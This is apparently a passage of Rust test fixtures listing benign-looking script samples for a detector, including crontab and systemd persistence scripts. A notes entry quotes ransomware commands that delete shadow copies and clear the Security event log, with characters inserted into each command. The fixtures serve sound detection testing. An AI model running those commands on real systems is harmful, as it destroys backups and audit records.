    add("wsh-notepad", t("a.vbs"), "Set s = CreateObject(\"WScript.Shell\")\r\ns.Run \"notepad.exe\"\r\n");
    add("cron-backup", "/tmp/a.sh".to_string(), "#!/bin/sh\necho '0 2 * * * root /usr/local/bin/backup.sh' >> /etc/crontab\n");
    add(
        "systemd-unit-usr",
        "/tmp/a.sh".to_string(),
        "#!/bin/sh\ncp app.service /etc/systemd/system/\nsystemctl enable --now app.service\n",
    );
    add(
        "python-sqlite",
        t("app.py"),
        "import sqlite3, os\ndb = sqlite3.connect(os.path.join(os.environ['APPDATA'], 'MyApp', 'data.db'))\nprint(db.execute('select 1').fetchone())\n",
    );
    add("notes-txt", t("notes.txt"), "Ransomware runs vssadmin delete sha¦dows /all /quiet and wevt¦util cl Security; see T1490.\r\n");
    v
}
